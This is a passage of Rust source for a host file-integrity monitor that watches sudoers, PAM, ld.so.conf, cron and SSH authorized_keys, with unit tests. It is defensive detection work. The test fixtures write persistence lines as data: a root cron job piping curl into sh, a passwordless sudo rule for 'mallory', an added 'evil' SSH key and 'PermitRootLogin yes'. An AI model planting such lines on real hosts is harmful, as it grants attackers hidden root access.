/// in the ld.so.conf next to it names, normally `*.conf`. Looks at that file
/// and at everything in the directory. Yes when in doubt, as for sudo.
fn ld_may_include(dir: &Path, name: &str) -> bool {
    let mut files = vec![dir.with_file_name("ld.so.conf")];
    let Ok(rd) = std::fs::read_dir(dir) else {
        return true;
    };
    for (n, e) in rd.enumerate() {
        match e {
            Ok(e) if n < MAX_DIR_ENTRIES => files.push(e.path()),
            _ => return true,
        }
    }
    files.iter().enumerate().any(|(n, f)| {
        let mut b = Vec::new();
        match open_regular(f) {
            Ok(Some(r)) => match r.take(MAX_LD_CONF_BYTES + 1).read_to_end(&mut b) {
                Ok(len) if len as u64 <= MAX_LD_CONF_BYTES => {}
                _ => return true,
            },
            // Gone since it was listed: the next pass's to judge.
            Err(e) if n > 0 && gone(&e) => return false,
            _ => return n == 0 || !f.is_dir(),
        }
        String::from_utf8_lossy(&b)
            .lines()
            .any(|l| ld_include_may_reach(l, dir, name))
    })
}

/// Could this ld.so.conf line make the linker read `dir`/`name`, directly or
/// through a file that is not in `dir`? (Relative patterns start at the
/// directory of the file they are in: ld.so.conf's, or `dir` itself.)
fn ld_include_may_reach(line: &str, dir: &Path, name: &str) -> bool {
    let line = line.split('#').next().unwrap_or("").trim_start();
    let Some(patterns) = line
        .strip_prefix("include")
        .filter(|p| p.starts_with([' ', '\t']))
    else {
        return false;
    };
    patterns.split_whitespace().any(|p| {
        let (parent, file) = p.rsplit_once('/').unwrap_or(("", p));
        // Only "*" in the file name is worked out here.
        if p.contains(['?', '[', '\\']) || parent.contains('*') {
            return true;
        }
        let up = dir.parent().unwrap_or(Path::new("/"));
        if ![up, dir]
            .iter()
            .any(|base| same_dir(&base.join(parent), dir))
        {
            return true;
        }
        match file.split_once('*') {
            None => file == name,
            Some((_, end)) if end.contains('*') => true,
            Some((start, end)) => {
                name.len() >= start.len() + end.len()
                    && name.starts_with(start)
                    && name.ends_with(end)
            }
        }
    })
}

/// The same directory, also through a link: macOS's sudoers says
/// /private/etc/sudoers.d.
fn same_dir(a: &Path, b: &Path) -> bool {
    a == b
        || matches!(
            (std::fs::canonicalize(a), std::fs::canonicalize(b)),
            (Ok(a), Ok(b)) if a == b
        )
}

/// Is this a name package managers give a file they are unpacking, or a version
/// they set aside? Only these exact forms: unlike sudo, PAM skips no names, so
/// a dot alone means nothing here.
fn package_leftover(name: &str) -> bool {
    const SUFFIXES: [&str; 15] = [
        ".dpkg-new",
        ".dpkg-tmp",
        ".dpkg-old",
        ".dpkg-dist",
        ".ucf-new",
        ".ucf-old",
        ".ucf-dist",
        ".rpmnew",
        ".rpmsave",
        ".rpmorig",
        ".pacnew",
        ".pacsave",
        ".pacorig",
        // Debian's pam-auth-update, which every systemd update runs.
        ".pam-new",
        ".pam-old",
    ];
    SUFFIXES
        .iter()
        .any(|s| name.strip_suffix(s).is_some_and(|n| !n.is_empty()))
        // rpm unpacks to "sudo;65a1b2c3" and renames.
        || name.rsplit_once(';').is_some_and(|(n, id)| {
            !n.is_empty() && id.len() == 8 && id.bytes().all(|b| b.is_ascii_hexdigit())
        })
}

const MAX_PAM_BYTES: u64 = 256 * 1024;

/// Everything in a PAM directory, to look for the names of other files in.
/// None when it cannot all be read. A file elsewhere that is included from
/// here is not followed: whoever can change that one needs no file in here.
fn pam_text(dir: &Path) -> Option<String> {
    let mut all = Vec::new();
    for (n, e) in std::fs::read_dir(dir).ok()?.enumerate() {
        let p = e.ok().filter(|_| n < MAX_DIR_ENTRIES)?.path();
        match open_regular(&p) {
            Ok(Some(r)) => {
                let left = MAX_PAM_BYTES - all.len() as u64;
                if r.take(left + 1).read_to_end(&mut all).ok()? as u64 > left {
                    return None;
                }
                all.push(b'\n');
                if all.len() as u64 > MAX_PAM_BYTES {
                    return None;
                }
            }
            // Gone since it was listed: the next pass's to judge.
            Err(e) if gone(&e) => {}
            _ if p.is_dir() => {}
            _ => return None,
        }
    }
    let text = String::from_utf8_lossy(&all).to_lowercase();
    Some(text.replace("\\\n", ""))
}

/// The finding for an entry of a watched directory. `pam` is that directory's
/// `pam_text`, read once per pass and only when needed.
fn entry_finding(
    wt: &Watch,
    dir: &Path,
    pam: &OnceCell<Option<String>>,
    path: &str,
    old: &str,
    new: &str,
) -> Finding {
    let mut f = finding(wt, path, old, new);
    let name = Path::new(path)
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    if wt.rule == "fim.ld_preload" && !ld_may_include(dir, &name) {
        f.severity = f.severity.min(Severity::Medium);
        f.detail = format!(
            "{} The dynamic linker does not read this file: no include in ld.so.conf matches its name. Package upgrades use such names for temporary files. It would take effect if it were renamed or included.",
            f.detail
        );
    }
    if wt.rule == "fim.sudoers" && sudo_skips(&name) && !sudo_may_include(dir, &name) {
        f.severity = f.severity.min(Severity::Medium);
        f.detail = format!(
            "{} sudo does not read this file: it skips names that contain a dot or end in '~', which package upgrades and editors use for temporary files. It would take effect if it were renamed or included.",
            f.detail
        );
    }
    if wt.rule == "fim.pam"
        && package_leftover(&name)
        && pam
            .get_or_init(|| pam_text(dir))
            .as_ref()
            .is_some_and(|t| !t.contains(&name.to_lowercase()))
    {
        f.severity = f.severity.min(Severity::Medium);
        f.detail = format!(
            "{} The name is one package tools use for a file they are installing or an old version they keep{}",
            f.detail,
            if new == ABSENT {
                ". They remove or rename these themselves."
            } else {
                ", and no other file in this directory mentions it, so logins normally do not use it. If no package was being updated, check that no program is set to use a PAM service of this name."
            }
        );
    }
    f
}

pub struct Fim {
    watches: Vec<Watch>,
    canaries: Vec<Watch>,
    /// Paths with too many entries to watch them all, and when a pass last
    /// found them so.
    partly: RefCell<BTreeMap<String, Instant>>,
}

impl Fim {
    pub fn new(cfg: &Config) -> Fim {
        let defaults = if cfg.watch.disable_defaults {
            Vec::new()
        } else {
            let extended = super::extended::watches().into_iter();
            let mut all = default_watches();
            all.extend(extended.filter(|w| super::rule_active(cfg, w.rule)));
            all
        };
        // A change is found once, by the first of the watches that cover the
        // file. So the paths the operator names come before the rules that are
        // off, which would find it and report nothing.
        let (mut watches, off): (Vec<_>, Vec<_>) = defaults
            .into_iter()
            .partition(|w| super::rule_active(cfg, w.rule));
        for f in &cfg.watch.files {
            watches.push(Watch {
                path: f.clone(),
                rule: "fim.watched",
                severity: Severity::High,
                what: "watched path",
            });
        }
        watches.extend(off);
        let canaries = cfg
            .watch
            .canaries
            .iter()
            .map(|f| Watch {
                path: f.clone(),
                rule: "canary.tripped",
                severity: Severity::Critical,
                what: "canary",
            })
            .collect();
        Fim {
            watches,
            canaries,
            partly: RefCell::default(),
        }
    }

    /// Everything watched but the canaries.
    pub fn watches(&self) -> &[Watch] {
        &self.watches
    }

    /// The programs that `PROGRAM_RULE` watches.
    pub fn programs(&self) -> impl Iterator<Item = &str> {
        self.watches
            .iter()
            .filter(|w| w.rule == PROGRAM_RULE)
            .map(|w| w.path.as_str())
    }

    /// Watches these programs and nothing else.
    #[cfg(all(test, unix))]
    pub fn for_programs(paths: Vec<String>) -> Fim {
        let watch = |p: String| w(&p, PROGRAM_RULE, Severity::High, "system binary");
        Fim {
            watches: paths.into_iter().map(watch).collect(),
            canaries: vec![],
            partly: RefCell::default(),
        }
    }

    /// Directories for the kernel to report changes in, each with the
    /// entry names that matter (None: all of them). A file is watched
    /// through its directory, which also sees it replaced or created; one
    /// not there yet, through the nearest directory that is.
    pub fn watch_dirs(&self) -> Vec<(PathBuf, Option<Vec<String>>)> {
        self.dirs_of(&|_| true)
    }

    /// The same for these rules only.
    pub fn dirs_of(&self, rule: &dyn Fn(&str) -> bool) -> Vec<(PathBuf, Option<Vec<String>>)> {
        let mut m: BTreeMap<PathBuf, Option<BTreeSet<String>>> = BTreeMap::new();
        let all = self.watches.iter().chain(&self.canaries);
        for wt in all.filter(|w| rule(w.rule)) {
            if !wt.path.starts_with('/') && !wt.path.starts_with("~*/") {
                continue;
            }
            for p in expand(&wt.path) {
                let is_dir = |p: &Path| look(p).is_ok_and(|m| m.is_dir());
                if is_dir(&p) {
                    m.insert(p, None);
                    continue;
                }
                let mut at = p.as_path();
                let found = loop {
                    let (Some(dir), Some(name)) = (at.parent(), at.file_name()) else {
                        break None;
                    };
                    if is_dir(dir) {
                        break Some((dir.to_path_buf(), name.to_string_lossy().into_owned()));
                    }
                    at = dir;
                };
                if let Some((dir, name)) = found {
                    if let Some(set) = m.entry(dir).or_insert_with(|| Some(BTreeSet::new())) {
                        set.insert(name);
                    }
                }
            }
        }
        m.into_iter()
            .map(|(d, n)| (d, n.map(|s| s.into_iter().collect())))
            .collect()
    }

    /// Canaries are cheap and checked on every pass.
    pub fn scan_canaries(&self, state: &mut State) -> Vec<Finding> {
        let mut out = Vec::new();
        for wt in &self.canaries {
            self.note_listed(check_watch(wt, state, &mut out));
        }
        out
    }

    /// Say once in the log that a path is watched only in part.
    fn note_listed(&self, listed: Vec<(String, Listed)>) {
        let mut partly = self.partly.borrow_mut();
        for (path, listed) in listed {
            // Whoever can create a directory below a pattern chose its name.
            let path = crate::state::plain(&path, 200);
            match listed {
                Listed::All => {}
                Listed::Part => {
                    if !partly.contains_key(&path) {
                        crate::warn!(
                            "watched only in part: {}. There are more than {} entries, and a change to one beyond those goes unnoticed. Name the files that matter one by one in `files` under [watch], and turn on the rule fim.watched",
                            path,
                            MAX_DIR_ENTRIES
                        );
                    }
                    partly.insert(path, Instant::now());
                }
                // Nothing says that it got smaller.
                Listed::Unknown => {
                    if let Some(at) = partly.get_mut(&path) {
                        *at = Instant::now();
                    }
                }
            }
        }
    }

    /// The paths that are watched only in part. One stays among them until
    /// it was small enough for all of `settle`: the number of entries may go
    /// up and down around the limit.
    pub fn partly_watched(&self, settle: Duration) -> PartlyWatched {
        let mut partly = self.partly.borrow_mut();
        partly.retain(|path, at| {
            let still = at.elapsed() < settle;
            if !still {
                crate::info!(
                    "{} no longer has more than {} entries",
                    path,
                    MAX_DIR_ENTRIES
                );
            }
            still
        });
        PartlyWatched {
            limit: MAX_DIR_ENTRIES as u64,
            paths: partly.keys().take(MAX_PARTLY_NAMED).cloned().collect(),
            more: partly.len().saturating_sub(MAX_PARTLY_NAMED) as u64,
        }
    }

    pub fn scan(&self, state: &mut State) -> Vec<Finding> {
        let mut out = Vec::new();
        for wt in &self.watches {
            self.note_listed(check_watch(wt, state, &mut out));
        }
        for (prog, args, what) in command_watches() {
            let key = format!("cmd:{} {}", prog, args.join(" "));
            let Some(o) = crate::util::run_cmd(prog, &args, std::time::Duration::from_secs(10))
            else {
                continue;
            };
            let new = if o.ok {
                tripvex_common::sha256_hex(o.stdout.as_bytes())
            } else {
                ABSENT.to_string()
            };
            match state.files.get(&key).cloned() {
                Some(old) if old != new => {
                    out.push(
                        Finding::new("persist.run_key", Severity::High, format!("{} changed", what))
                            .key(format!("{}|{}", key, new))
                            .detail(format!(
                                "The autorun location '{}' changed. Programs listed there start automatically; attackers use it for persistence.",
                                what
                            ))
                            .ev("query", &key[4..])
                            .ev("current", crate::util::clip(o.stdout.trim(), 1500)),
                    );
                    state.files.insert(key, new);
                    state.touch();
                }
                Some(_) => {}
                None => {
                    state.files.insert(key, new);
                    state.touch();
                }
            }
        }
        out
    }
}

/// Homes of uid-0 accounts in passwd-format text, wherever they are.
fn root_homes(passwd: &str) -> Vec<PathBuf> {
    passwd
        .lines()
        .map(|l| l.split(':').collect::<Vec<_>>())
        .filter(|f| f.len() >= 7 && f[2].trim().trim_start_matches(['+', '-']) == "0")
        .map(|f| PathBuf::from(f[5]))
        .filter(|h| h.is_absolute() && h != Path::new("/"))
        .collect()
}

/// Returns what was listed for this watch, and how much of it was seen.
fn check_watch(wt: &Watch, state: &mut State, out: &mut Vec<Finding>) -> Vec<(String, Listed)> {
    // Keys in a root account's home are as serious as root's, also when the
    // path matches a watch for ordinary users.
    let root = if wt.rule == KEYS_RULE && wt.path.contains('*') && cfg!(unix) {
        crate::util::read_lossy("/etc/passwd")
            .map(|t| root_homes(&t))
            .unwrap_or_default()
    } else {
        Vec::new()
    };
    check_watch_with(wt, &root, &ClusterFs::here(), state, out)
}

fn check_watch_with(
    wt: &Watch,
    root_homes: &[PathBuf],
    pve: &ClusterFs,
    state: &mut State,
    out: &mut Vec<Finding>,
) -> Vec<(String, Listed)> {
    let as_root = Watch {
        severity: Severity::Critical,
        ..wt.clone()
    };
    let (paths, of_pattern) = expand_listed(&wt.path);
    // For a pattern, a path never seen before means that a home appeared
    // since the first pass: whatever is in it now is new. (Not when there
    // are too many to list them all.)
    let glob =
        wt.path.contains('*') && !of_pattern.as_ref().is_some_and(|(_, l)| *l == Listed::Part);
    let appeared = glob && state.globs.contains(&wt.path);
    let mut listed: Vec<_> = of_pattern.into_iter().collect();
    for path in paths {
        match look(&path) {
            Ok(m) if m.is_dir() => {
                let seen = check_dir(wt, &path, pve, state, out);
                listed.push((path.to_string_lossy().into_owned(), seen));
                continue;
            }
            // Perhaps a directory whose file server does not answer.
            Err(e) if !gone(&e) => {
                listed.push((path.to_string_lossy().into_owned(), Listed::Unknown));
            }
            _ => {}
        }
        let new = appeared && !state.files.contains_key(&*path.to_string_lossy());
        let of_root = root_homes.iter().any(|h| path.starts_with(h));
        let wt_here = if of_root { &as_root } else { wt };
        check_file(wt_here, &path, pve, state, out);
        if new {
            if let Some(fp) = state.files.get(&*path.to_string_lossy()) {
                if fp != ABSENT && fp != UNKNOWN {
                    let mut f = finding(wt, &path.to_string_lossy(), ABSENT, fp);
                    // A home that is mounted on login also looks like this:
                    // worth a page, not worth cutting the host off.
                    f.severity = f.severity.min(Severity::High);
                    out.push(f);
                }
            }
        }
    }
    if glob && state.globs.insert(wt.path.clone()) {
        state.touch();
    }
    listed
}

/// Stored by an older agent, and unchanged since: upgraded silently instead
/// of alerting on every watched file after an upgrade.
fn same_but_older_format(old: &str, new: &str) -> bool {
    // Without mode and owner: same content means unchanged.
    (!old.contains('|') && new.contains('|') && split_fp(new).0 == old)
        // Older agents hashed what a link to a device led to; the recorded
        // file type shows it was never a regular file.
        || (new == "special" && mode_of(split_fp(old).1).is_some_and(|m| m & 0o170000 != 0o100000))
}

/// `fingerprint`, but a file on Proxmox VE's cluster file system (root's
/// authorized_keys is a link into it) is UNKNOWN, not deleted, while that is
/// not mounted: at boot, and when its service restarts.
fn fingerprint_with(path: &Path, pve: &ClusterFs) -> String {
    settled(path, pve, &mut || fingerprint(path))
}

fn settled(path: &Path, pve: &ClusterFs, read: &mut dyn FnMut() -> String) -> String {
    let fp = read();
    if (fp != ABSENT && !fp.starts_with("unreadable:")) || !pve.is_named_by(path) {
        return fp;
    }
    let Some(mounted) = (pve.mounted)() else {
        return fp;
    };
    // It may have come or gone while it was read. What is at that place now
    // is reported, also if it cannot be read: sshd may be able to.
    let fp = read();
    if fp == ABSENT && !mounted {
        return UNKNOWN.to_string();
    }
    fp
}

/// Files on Proxmox VE's cluster file system are shown read-only while the node
/// has no quorum: 0600 as 0400 (root's keys), 0640 as 0440 (the backup jobs).
/// Nobody changed them: same content, same owner and group.
fn quorum_changed(old: &str, new: &str) -> bool {
    let ((oc, om), (nc, nm)) = (split_fp(old), split_fp(new));
    oc == nc && quorum_mode(om, nm)
}

/// The mode and owner part of that.
fn quorum_mode(om: &str, nm: &str) -> bool {
    let owner = |m| str::split_once(m, '|').map(|(_, o)| o);
    owner(om).is_some()
        && owner(om) == owner(nm)
        && matches!(
            (mode_of(om), mode_of(nm)),
            (Some(a), Some(b)) if a & 0o170000 == 0o100000 && a ^ b == 0o200
        )
}

/// Is a fingerprint that differs from the stored one still no change?
fn no_change(path: &Path, old: &str, new: &str, pve: &ClusterFs) -> bool {
    same_but_older_format(old, new) || (quorum_changed(old, new) && pve.holds(path))
}

const KEYS_RULE: &str = "fim.authorized_keys";
const MAX_KEYS_BYTES: usize = 1024 * 1024;

/// (options, type, key) of a line in an authorized_keys file, split up as sshd
/// does it. None: a comment, or nothing sshd takes for a key.
fn ssh_key(line: &[u8]) -> Option<(&[u8], &[u8], &[u8])> {
    ssh_key_parts(line).map(|(options, kind, key, _)| (options, kind, key))
}

/// The same, with the comment behind the key.
#[allow(clippy::type_complexity)]
pub(super) fn ssh_key_parts(line: &[u8]) -> Option<(&[u8], &[u8], &[u8], &[u8])> {
    fn trim(l: &[u8]) -> &[u8] {
        let n = l.iter().take_while(|c| matches!(c, b' ' | b'\t')).count();
        &l[n..]
    }
    /// The first field and the rest; blanks within quotes do not end it.
    fn field(l: &[u8]) -> (&[u8], &[u8]) {
        let (mut i, mut quoted) = (0, false);
        while i < l.len() && (quoted || !matches!(l[i], b' ' | b'\t')) {
            if l[i] == b'\\' && l.get(i + 1) == Some(&b'"') {
                i += 1;
            } else if l[i] == b'"' {
                quoted = !quoted;
            }
            i += 1;
        }
        let i = i.min(l.len());
        (&l[..i], trim(&l[i..]))
    }
    let is_type = |t: &[u8]| {
        ["ssh-", "ecdsa-sha2-", "sk-ssh-", "sk-ecdsa-"]
            .iter()
            .any(|p| t.starts_with(p.as_bytes()))
    };
    let line = trim(line);
    if line.starts_with(b"#") {
        return None;
    }
    let (first, rest) = field(line);
    let (options, kind, rest) = if is_type(first) {
        (&line[..0], first, rest)
    } else {
        let (kind, rest) = field(rest);
        (first, kind, rest)
    };
    let (key, comment) = field(rest);
    (is_type(kind) && !key.is_empty()).then_some((options, kind, key, comment))
}

/// The keys in `text`: a line that has the same key with the same options as
/// one before it changes nothing for sshd. Order counts, and so does every
/// line that is no key.
fn key_list(text: &[u8]) -> KeyList {
    let mut seen = BTreeSet::new();
    let mut h = Sha256::new();
    let mut lines = 0;
    for l in text.split(|c| *c == b'\n') {
        if l.iter().all(|c| matches!(c, b' ' | b'\t' | b'\r')) {
            continue;
        }
        lines += 1;
        if ssh_key(l).is_none_or(|k| seen.insert(k)) {
            h.update(l);
            h.update(b"\n");
        }
    }
    KeyList {
        of: tripvex_common::sha256_hex(text),
        keys: tripvex_common::hex(&h.finalize()),
        lines,
    }
}

/// The fingerprint of a file with SSH keys, and its content if that is of a
/// size to look into. Both are from one read: the file can be another one a
/// moment later.
fn fingerprint_keys(path: &Path, pve: &ClusterFs) -> (String, Option<Vec<u8>>) {
    let mut text = Vec::new();
    let fp = settled(path, pve, &mut || {
        text.clear();
        fingerprint_and(path, &mut |b| {
            let room = (MAX_KEYS_BYTES + 1).saturating_sub(text.len());
            text.extend_from_slice(&b[..b.len().min(room)]);
        })
    });
    let hashed = split_fp(&fp).0;
    let whole = hashed.len() == 64
        && hashed.bytes().all(|b| b.is_ascii_hexdigit())
        && text.len() <= MAX_KEYS_BYTES;
    (fp, whole.then_some(text))
}

/// Was the file only rewritten without keys that it had twice? Proxmox VE does
/// that to root's when its web service starts. Nobody gains or loses access.
/// (A repeated key that is added is still reported.)
fn only_repeats_removed(
    path: &Path,
    (old, new): (&str, &str),
    (was, is): (Option<&KeyList>, Option<&KeyList>),
    pve: &ClusterFs,
) -> bool {
    let (Some(was), Some(is)) = (was, is) else {
        return false;
    };
    let ((oc, om), (nc, nm)) = (split_fp(old), split_fp(new));
    oc != nc
        && was.of == oc
        && is.of == nc
        && was.keys == is.keys
        && is.lines <= was.lines
        && (om == nm || (quorum_mode(om, nm) && pve.holds(path)))
}

fn check_file(wt: &Watch, path: &Path, pve: &ClusterFs, state: &mut State, out: &mut Vec<Finding>) {
    let key = path.to_string_lossy().to_string();
    let (new, text) = if wt.rule == KEYS_RULE {
        fingerprint_keys(path, pve)
    } else {
        (fingerprint_with(path, pve), None)
    };
    if new == UNKNOWN {
        return;
    }
    // (Another watch may be on the same file: it leaves the list alone.)
    let (mut was, mut is) = (None, None);
    if wt.rule == KEYS_RULE {
        was = state.key_lists.get(&key).cloned();
        is = match &was {
            Some(w) if w.of == split_fp(&new).0 => was.clone(),
            _ => text.as_deref().map(key_list),
        };
        if is != was {
            match &is {
                Some(l) => state.key_lists.insert(key.clone(), l.clone()),
                None => state.key_lists.remove(&key),
            };
            state.touch();
        }
    }
    match state.files.get(&key) {
        // (Unknown: from the directory's own watch, when it was learned.)
        Some(old)
            if old == UNKNOWN
                || no_change(path, old, &new, pve)
                || only_repeats_removed(path, (old, &new), (was.as_ref(), is.as_ref()), pve) =>
        {
            state.files.insert(key, new);
            state.touch();
        }
        Some(old) if *old != new => {
            out.push(finding(wt, &key, old, &new));
            state.files.insert(key, new);
            state.touch();
        }
        Some(_) => {}
        None => {
            // First sight of this path: learn it.
            state.files.insert(key, new);
            state.touch();
        }
    }
}

fn check_dir(
    wt: &Watch,
    dir: &Path,
    pve: &ClusterFs,
    state: &mut State,
    out: &mut Vec<Finding>,
) -> Listed {
    let dir_key = dir.to_string_lossy().to_string();
    // A watched directory that did not exist when the baseline was taken
    // was recorded as an absent file. Everything in it now is new: an
    // attacker creating /etc/sudoers.d must not be learned silently.
    let appeared = state.files.get(&dir_key).is_some_and(|v| v == ABSENT);
    if appeared {
        state.files.remove(&dir_key);
        state.dirs.insert(dir_key.clone());
        state.touch();
    }
    let learned = state.dirs.contains(&dir_key);
    let pam = OnceCell::new();
    let mut present = BTreeSet::new();
    // If not listed in full, a missing entry proves nothing.
    let mut listed = Listed::All;
    let list = match list(dir) {
        Ok(rd) => Some(rd),
        Err(e) if gone(&e) => None,
        // A mount that is failing over: learn nothing, conclude nothing.
        Err(_) => return Listed::Unknown,
    };
    if let Some(rd) = list {
        for (n, e) in rd.enumerate() {
            if n >= MAX_DIR_ENTRIES {
                listed = Listed::Part;
                break;
            }
            let Ok(e) = e else {
                listed = Listed::Unknown;
                break;
            };
            let p = dir.join(e.file_name());
            let key = p.to_string_lossy().to_string();
            let new = fingerprint_with(&p, pve);
            present.insert(key.clone());
            match state.files.get(&key) {
                _ if new == UNKNOWN => {
                    // Cannot tell now. Before the baseline it is recorded as
                    // such, so that reading it later is not "a new file".
                    if !learned {
                        state.files.insert(key, new);
                        state.touch();
                    }
                }
                Some(old) if old == UNKNOWN || no_change(&p, old, &new, pve) => {
                    state.files.insert(key, new);
                    state.touch();
                }
                Some(old) if *old != new => {
                    out.push(entry_finding(wt, dir, &pam, &key, old, &new));
                    state.files.insert(key, new);
                    state.touch();
                }
                Some(_) => {}
                None => {
                    if learned {
                        out.push(entry_finding(wt, dir, &pam, &key, ABSENT, &new));
                    }
                    state.files.insert(key, new);
                    state.touch();
                }
            }
        }
    }
    if !learned {
        state.dirs.insert(dir_key);
        state.touch();
        return listed;
    }
    if listed != Listed::All {
        return listed;
    }
    // Entries that vanished from a learned directory.
    let gone: Vec<String> = state
        .files
        .iter()
        .filter(|(k, v)| {
            v.as_str() != ABSENT
                && Path::new(k.as_str()).parent() == Some(dir)
                && !present.contains(k.as_str())
        })
        .map(|(k, _)| k.clone())
        .collect();
    for key in gone {
        let old = state.files.remove(&key).unwrap_or_default();
        out.push(entry_finding(wt, dir, &pam, &key, &old, ABSENT));
        state.touch();
    }
    listed
}

#[cfg(test)]
mod tests {
    use super::*;

    // On a host that is no Proxmox VE node.
    const NO_PVE: fn() -> ClusterFs = || ClusterFs {
        dir: "/etc/pve".into(),
        mounted: || None,
    };
    #[cfg(unix)]
    fn check_watch_with(wt: &Watch, r: &[PathBuf], st: &mut State, out: &mut Vec<Finding>) {
        super::check_watch_with(wt, r, &NO_PVE(), st, out);
    }
    #[cfg(unix)]
    fn check_file(wt: &Watch, path: &Path, st: &mut State, out: &mut Vec<Finding>) {
        super::check_file(wt, path, &NO_PVE(), st, out)
    }
    fn check_dir(wt: &Watch, dir: &Path, st: &mut State, out: &mut Vec<Finding>) -> Listed {
        super::check_dir(wt, dir, &NO_PVE(), st, out)
    }

    fn tmpdir(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("tw-fim-{}-{}", name, std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn file_lifecycle() {
        let d = tmpdir("file");
        let f = d.join("canary.txt");
        std::fs::write(&f, "v1").unwrap();
        let wt = Watch {
            path: f.to_string_lossy().to_string(),
            rule: "canary.tripped",
            severity: Severity::Critical,
            what: "canary",
        };
        let mut st = State::default();
        let mut out = Vec::new();
        check_watch(&wt, &mut st, &mut out);
        assert!(out.is_empty(), "first pass only learns");
        check_watch(&wt, &mut st, &mut out);
        assert!(out.is_empty(), "unchanged file is quiet");
        std::fs::write(&f, "v2").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "modified");
        std::fs::remove_file(&f).unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out[1].evidence["change"], "deleted");
        std::fs::write(&f, "v3").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out[2].evidence["change"], "created");
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 3, "each change alerts once");
        // It could not be read when the baseline was learned.
        st.files.insert(wt.path.clone(), UNKNOWN.into());
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 3, "nobody changed it");
        std::fs::write(&f, "v4").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 4);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn dir_lifecycle() {
        let d = tmpdir("dir");
        std::fs::write(d.join("a"), "1").unwrap();
        let wt = Watch {
            path: d.to_string_lossy().to_string(),
            rule: "fim.cron",
            severity: Severity::Medium,
            what: "cron jobs",
        };
        let mut st = State::default();
        let mut out = Vec::new();
        check_watch(&wt, &mut st, &mut out);
        assert!(out.is_empty());
        std::fs::write(d.join("evil"), "* * * * * root sh").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "created");
        std::fs::remove_file(d.join("a")).unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 2);
        assert_eq!(out[1].evidence["change"], "deleted");
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 2);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn glob_expansion() {
        let d = tmpdir("glob");
        std::fs::create_dir_all(d.join("alice/.ssh")).unwrap();
        std::fs::create_dir_all(d.join("bob/.ssh")).unwrap();
        let pat = format!("{}/*/.ssh/authorized_keys", d.to_string_lossy());
        let got = expand(&pat);
        assert_eq!(got.len(), 2);
        assert!(got[0].ends_with("alice/.ssh/authorized_keys"));
        assert_eq!(expand("/etc/passwd"), vec![PathBuf::from("/etc/passwd")]);
        let _ = std::fs::remove_dir_all(&d);
    }

    fn watch(path: &Path, rule: &'static str, severity: Severity) -> Watch {
        Watch {
            path: path.to_string_lossy().to_string(),
            rule,
            severity,
            what: "test path",
        }
    }
    fn pass(wt: &Watch, st: &mut State) -> Vec<Finding> {
        let mut out = Vec::new();
        check_watch(wt, st, &mut out);
        out
    }
    fn fim_for(files: Vec<String>, canaries: Vec<String>) -> Fim {
        let mut cfg = Config::default();
        cfg.watch.disable_defaults = true;
        cfg.watch.files = files;
        cfg.watch.canaries = canaries;
        Fim::new(&cfg)
    }

    #[test]
    fn baseline_pass_is_quiet_then_changes_alert() {
        let d = tmpdir("baseline");
        std::fs::write(d.join("sshd_config"), "PermitRootLogin no\n").unwrap();
        std::fs::create_dir_all(d.join("cron.d")).unwrap();
        std::fs::write(
            d.join("cron.d/backup"),
            "0 3 * * * root /usr/local/bin/backup\n",
        )
        .unwrap();
        std::fs::create_dir_all(d.join("home/alice/.ssh")).unwrap();
        std::fs::write(
            d.join("home/alice/.ssh/authorized_keys"),
            "ssh-ed25519 AAAA alice\n",
        )
        .unwrap();
        let ds = d.to_string_lossy().to_string();
        let fim = fim_for(
            vec![
                format!("{}/sshd_config", ds),
                format!("{}/cron.d", ds),
                format!("{}/home/*/.ssh/authorized_keys", ds),
            ],
            vec![],
        );
        let mut st = State::default();
        assert!(fim.scan(&mut st).is_empty(), "baseline pass only learns");
        assert!(fim.scan(&mut st).is_empty(), "nothing changed");
        assert!(st.dirs.contains(&format!("{}/cron.d", ds)));

        std::fs::write(d.join("sshd_config"), "PermitRootLogin yes\n").unwrap();
        std::fs::write(
            d.join("home/alice/.ssh/authorized_keys"),
            "ssh-ed25519 AAAA alice\nssh-rsa BBBB evil\n",
        )
        .unwrap();
        std::fs::write(d.join("cron.d/zz"), "* * * * * root curl x|sh\n").unwrap();
        let f = fim.scan(&mut st);
        assert_eq!(
            f.len(),
            3,
            "{:?}",
            f.iter().map(|f| &f.title).collect::<Vec<_>>()
        );
        for x in &f {
            assert_eq!(
                (x.rule.as_str(), x.severity),
                ("fim.watched", Severity::High)
            );
        }
        let change = |suffix: &str| {
            f.iter()
                .find(|x| x.evidence["path"].replace('\\', "/").ends_with(suffix))
                .map(|x| x.evidence["change"].clone())
                .unwrap()
        };
        assert_eq!(change("sshd_config"), "modified");
        assert_eq!(change("authorized_keys"), "modified");
        assert_eq!(change("cron.d/zz"), "created");
        assert!(fim.scan(&mut st).is_empty(), "each change alerts once");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn modification_evidence_and_key_track_the_content() {
        let d = tmpdir("evidence");
        let f = d.join("sudoers");
        std::fs::write(&f, "abc").unwrap();
        let wt = watch(&f, "fim.sudoers", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::write(&f, "abc\nmallory ALL=(ALL) NOPASSWD: ALL\n").unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        let x = &out[0];
        assert_eq!(
            (x.rule.as_str(), x.severity),
            ("fim.sudoers", Severity::Critical)
        );
        assert_eq!(
            x.evidence["old_sha256"],
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
